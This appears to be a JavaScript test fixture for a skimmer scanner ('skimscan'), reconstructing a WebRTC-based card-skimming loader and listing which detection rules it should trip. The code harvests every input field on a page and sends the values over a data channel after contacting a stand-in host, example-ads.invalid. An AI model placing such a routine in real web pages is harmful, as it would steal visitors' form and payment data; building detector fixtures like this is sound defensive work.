/* RECONSTRUCTED loader - shape rebuilt from the public InfoHawk reporting
 * (27/11/2026). The real loader was Insds.js/gtage.js from an S3 bucket.
 * The exfil host is renamed to example-ads.invalid so it points nowhere
 * real. This file is a test fixture, not a working skimmer: the exfil
 * host does not resolve and no card data leaves the test machine.
 *
 * Expected skimscan verdict: BLOCKED (S1, S2, S3, S4 fail).
 * - S1: loader host is third-party and not in the allowlist.
 * - S2: WebRTC data channel together with dynamic code (S3).
 * - S3: chunk load + SHA-256 check, then eval.
 * - S4: fetch to a host outside CSP connect-src ('self').
 * S5 does not fire: the loader harvests inputs generically, with no
 * card-field selector. S7 passes: the CSP is present and tight.
 */
(function () {
  var relay = "https://example-ads.invalid";
  fetch("https://example-ads.invalid/_cf/ice").then(function (r) {
    return r.text();
  }).then(function (token) {
    fetch("https://example-ads.invalid/_cf/rel", {
      method: "POST",
      body: token,
    });
    var pc = new RTCPeerConnection({
      iceServers: [{ urls: "turn:turn.cloudflare.com:3478" }],
    });
    var channel = pc.createDataChannel("exfil");
    channel.onopen = function () {
      var values = [];
      document.querySelectorAll("input").forEach(function (el) {
        values.push(el.value);
      });
      var joined = values.join("|");
      var chunks = [];
      for (var i = 0; i < joined.length; i += 64) {
        chunks.push(joined.slice(i, i + 64));
      }
      chunks.forEach(function (chunk) {
        crypto.subtle
          .digest("SHA-256", new TextEncoder().encode(chunk))
          .then(function () {
            channel.send(chunk);
          });
      });
      eval("window.__loaderDone = true;");
    };
  });
  void relay;
})();
